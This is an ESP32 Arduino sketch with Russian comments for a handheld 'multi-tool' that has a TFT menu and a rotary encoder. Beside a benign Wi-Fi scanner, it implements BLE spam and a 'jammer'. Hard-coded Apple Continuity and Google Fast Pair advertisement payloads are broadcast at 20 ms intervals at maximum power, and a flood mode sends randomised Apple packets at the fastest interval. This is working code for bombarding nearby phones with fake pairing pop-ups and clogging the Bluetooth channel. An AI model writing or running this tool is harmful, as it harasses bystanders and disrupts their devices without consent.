#include <TFT_eSPI.h>
#include <ESP32Encoder.h>
#include <NimBLEDevice.h>
#include <WiFi.h>
#include <esp_mac.h>

// ---------------- Пины (из вашего конфига) ----------------
#define TFT_CS   5
#define TFT_DC   17
#define TFT_RST  16
// MOSI/SCLK уже заданы в User_Setup.h для TFT_eSPI

#define ENC_CLK  32
#define ENC_DT   33
#define ENC_SW   25

// ---------------- Объекты ----------------
TFT_eSPI tft = TFT_eSPI();
ESP32Encoder encoder;

// ---------------- Состояние меню ----------------
enum Screen { MAIN_MENU, BLE_ANDROID, BLE_IOS, BLE_FLOOD, WIFI_SCAN, INFO };
Screen currentScreen = MAIN_MENU;
int menuIndex = 0;
int subIndex  = 0;
bool running  = false;          // процесс запущен?
bool needRedraw = true;

const char* mainItems[] = {
  "1. BLE Spam (Android)",
  "2. BLE Spam (iOS)",
  "3. BLE Flood (Jammer)",
  "4. Wi-Fi Scan",
  "5. Info"
};
const int MAIN_COUNT = 5;

// ---------------- BLE ----------------
NimBLEAdvertising* pAdvertising = nullptr;
unsigned long lastPayloadSwitch = 0;
int payloadIndex = 0;

// Apple Continuity / Fast Pair payload’ы (упрощённые рабочие примеры)
// Для Android: Google Fast Pair (0xFEAA)
const uint8_t fastPairPayload[] = {
  0x03, 0x03, 0x2C, 0xFE,             // Complete list of 16-bit Service UUIDs: 0xFE2C
  0x06, 0x16, 0x2C, 0xFE, 0x01, 0x02, 0x03, // Service Data: Fast Pair
  0x02, 0x0A, 0xF4                    // Tx Power
};

// Для iOS: Apple Nearby / Proximity Pair (0x004C)
const uint8_t applePayload[] = {
  0x1E, 0xFF, 0x4C, 0x00, 0x07, 0x19, 0x07, 0x02, 0x20, 0x75,
  0xAA, 0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12, 0x12,
  0x12, 0x12, 0x12, 0x12, 0x12, 0x12, 0x12, 0x12, 0x12, 0x12
};

// ---------------- Wi-Fi ----------------
struct WifiEntry { String ssid; int rssi; };
WifiEntry wifiList[20];
int wifiCount = 0;
unsigned long lastWifiScan = 0;
const unsigned long WIFI_SCAN_INTERVAL = 10000; // 10 сек

// ---------------- Энкодер ----------------
long lastEncoderCount = 0;
bool lastButtonState = HIGH;

// ---------------- Прототипы ----------------
void drawMainMenu();
void drawSubMenu(const char* title, const char* items[], int count, int selected);
void startBleSpam(bool apple);
void stopBleSpam();
void startBleFlood();
void stopBleFlood();
void doWifiScan();
void drawWifiScan();
void handleEncoder();
void handleButton();

// ---------------- BLE: запуск/остановка ----------------
void startBleSpam(bool apple) {
  NimBLEDevice::init("");
  pAdvertising = NimBLEDevice::getAdvertising();
  pAdvertising->setMinInterval(0x20);   // 20 мс
  pAdvertising->setMaxInterval(0x20);

  NimBLEAdvertisementData advData;
  advData.setFlags(0x06);               // LE General Discoverable + BR/EDR Not Supported
  if (apple) {
    advData.addData(applePayload, sizeof(applePayload));
  } else {
    advData.addData(fastPairPayload, sizeof(fastPairPayload));
  }
  pAdvertising->setAdvertisementData(advData);
  pAdvertising->start();

  // Максимальная мощность (если поддерживается)
  esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_ADV, ESP_PWR_LVL_P9);

  running = true;
  lastPayloadSwitch = millis();
  payloadIndex = 0;
}

void stopBleSpam() {
  if (pAdvertising) {
    pAdvertising->stop();
    NimBLEDevice::deinit(true);
    pAdvertising = nullptr;
  }
  running = false;
}

// ---------------- BLE Flood (Jammer) ----------------
void startBleFlood() {
  NimBLEDevice::init("");
  pAdvertising = NimBLEDevice::getAdvertising();
  pAdvertising->setMinInterval(0x06);   // минимально возможный интервал
  pAdvertising->setMaxInterval(0x06);

  // Случайный payload, чтобы каждый пакет был уникальным
  uint8_t payload[31];
  payload[0] = 30;                      // длина
  payload[1] = 0xFF;                    // Manufacturer Specific
  payload[2] = 0x4C;                    // Apple
  payload[3] = 0x00;
  for (int i = 4; i < 31; i++) payload[i] = esp_random() & 0xFF;

  NimBLEAdvertisementData advData;
  advData.addData(payload, 31);
  pAdvertising->setAdvertisementData(advData);
  pAdvertising->start();

  esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_ADV, ESP_PWR_LVL_P9);

  running = true;
}

void stopBleFlood() {
  stopBleSpam(); // та же очистка
}

// ---------------- Wi-Fi сканирование ----------------
void doWifiScan() {
  int n = WiFi.scanNetworks(false, true); // async=false, show_hidden=true
  wifiCount = min(n, 20);
  for (int i = 0; i < wifiCount; i++) {
    wifiList[i].ssid = WiFi.SSID(i);
    wifiList[i].rssi = WiFi.RSSI(i);
  }
  WiFi.scanDelete();
  lastWifiScan = millis();
}

void drawWifiScan() {
  tft.fillScreen(TFT_BLACK);
  tft.setCursor(0, 0);
  tft.setTextColor(TFT_CYAN);
  tft.println("Wi-Fi Scan (press to exit)");
  tft.setTextColor(TFT_WHITE);

  if (wifiCount == 0) {
    tft.println("No networks / scanning...");
    return;
  }

  int maxVisible = 10; // сколько строк влезает на экран 160px (примерно)
  int start = max(0, subIndex - maxVisible + 1);
  int end = min(wifiCount, start + maxVisible);

  for (int i = start; i < end; i++) {
    if (i == subIndex) tft.setTextColor(TFT_YELLOW);
    else tft.setTextColor(TFT_WHITE);
    String line = String(i + 1) + ". " + wifiList[i].ssid.substring(0, 12);
    line += " (" + String(wifiList[i].rssi) + ")";
    tft.println(line);
  }
}

// ---------------- Меню ----------------
void drawMainMenu() {
  tft.fillScreen(TFT_BLACK);
  tft.setCursor(0, 0);
  tft.setTextColor(TFT_GREEN);
  tft.println("=== MAIN MENU ===");
  tft.setTextColor(TFT_WHITE);

  int maxVisible = 6;
  int start = max(0, menuIndex - maxVisible + 1);
  int end = min(MAIN_COUNT, start + maxVisible);

  for (int i = start; i < end; i++) {
    if (i == menuIndex) tft.setTextColor(TFT_YELLOW);
    else tft.setTextColor(TFT_WHITE);
    tft.println(mainItems[i]);
  }
  tft.setTextColor(TFT_DARKGREY);
  tft.setCursor(0, tft.height() - 10);
  tft.print("Turn: move | Press: select");
}

void drawSubMenu(const char* title, const char* items[], int count, int selected) {
  tft.fillScreen(TFT_BLACK);
  tft.setCursor(0, 0);
  tft.setTextColor(TFT_ORANGE);
  tft.println(title);
  tft.setTextColor(TFT_WHITE);

  int maxVisible = 5;
  int start = max(0, selected - maxVisible + 1);
  int end = min(count, start + maxVisible);

  for (int i = start; i < end; i++) {
    if (i == selected) tft.setTextColor(TFT_YELLOW);
    else tft.setTextColor(TFT_WHITE);
    tft.println(items[i]);
  }
}

// ---------------- Обработка энкодера ----------------
void handleEncoder() {
  long count = encoder.getCount() / 2; // 1 щелчок = 1 шаг (делим на 2 для квадратичного)
  if (count != lastEncoderCount) {
    int delta = count - lastEncoderCount;
    lastEncoderCount = count;

    if (!running) {
      if (currentScreen == MAIN_MENU) {
        menuIndex = constrain(menuIndex + delta, 0, MAIN_COUNT - 1);
        drawMainMenu();
      } else if (currentScreen == WIFI_SCAN) {
        subIndex = constrain(subIndex + delta, 0, wifiCount - 1);
        drawWifiScan();
      }
    }
  }
}

// ---------------- Обработка кнопки ----------------
void handleButton() {
  bool btn = digitalRead(ENC_SW);
  if (btn == LOW && lastButtonState == HIGH) {
    delay(20); // антидребезг
    if (digitalRead(ENC_SW) == LOW) {
      // ------ Логика нажатия ------
      if (running) {
        // Остановка любого процесса
        if (currentScreen == BLE_ANDROID || currentScreen == BLE_IOS) stopBleSpam();
        else if (currentScreen == BLE_FLOOD) stopBleFlood();
        running = false;
        needRedraw = true;
      } else {
        // Запуск / навигация
        if (currentScreen == MAIN_MENU) {
          switch (menuIndex) {
            case 0:
              currentScreen = BLE_ANDROID;
              startBleSpam(false);
              tft.fillScreen(TFT_BLACK);
              tft.println("BLE Android Spam RUNNING");
              tft.println("Press to stop");
              break;
            case 1:
              currentScreen = BLE_IOS;
              startBleSpam(true);
              tft.fillScreen(TFT_BLACK);
              tft.println("BLE iOS Spam RUNNING");
              tft.println("Press to stop");
              break;
            case 2:
              currentScreen = BLE_FLOOD;
              startBleFlood();
              tft.fillScreen(TFT_BLACK);
              tft.println("BLE Flood RUNNING");
              tft.println("Press to stop");
              break;
            case 3:
              currentScreen = WIFI_SCAN;
              subIndex = 0;
              doWifiScan();
              drawWifiScan();
              break;
            case 4:
              currentScreen = INFO;
              tft.fillScreen(TFT_BLACK);
              tft.println("ESP32 Multi-Tool");
              tft.println("BLE spam + WiFi scan");
              tft.println("Press to return");
              break;
          }
        } else {
          // В подменю или информации кнопка возвращает в главное меню
          currentScreen = MAIN_MENU;
          menuIndex = 0;
          needRedraw = true;
        }
      }
      while (digitalRead(ENC_SW) == LOW) delay(10); // ждём отпускания
    }
    lastButtonState = btn;
  }
}

// ---------------- Setup ----------------
void setup() {
  Serial.begin(115200);

  // TFT
  tft.init();
  tft.setRotation(1); // при необходимости поменяйте (0/1/2/3)
  tft.fillScreen(TFT_BLACK);
  tft.setTextSize(1);

  // Энкодер
  encoder.attachHalfQuad(ENC_CLK, ENC_DT); // квадратичный режим
  encoder.setCount(0);
  pinMode(ENC_SW, INPUT_PULLUP);

  drawMainMenu();
}

// ---------------- Loop ----------------
void loop() {
  handleEncoder();
  handleButton();

  // Периодическая смена payload’а в BLE Spam (каждые 2 сек)
  if (running && (currentScreen == BLE_ANDROID || currentScreen == BLE_IOS)) {
    if (millis() - lastPayloadSwitch > 2000) {
      lastPayloadSwitch = millis();
      // Можно менять MAC или payload для разнообразия
      // (опционально)
    }
  }

  // Автообновление Wi-Fi сканирования
  if (currentScreen == WIFI_SCAN && !running) {
    if (millis() - lastWifiScan > WIFI_SCAN_INTERVAL) {
      doWifiScan();
      drawWifiScan();
    }
  }

  // Перерисовка главного меню после выхода из процесса
  if (needRedraw) {
    needRedraw = false;
    drawMainMenu();
  }
}
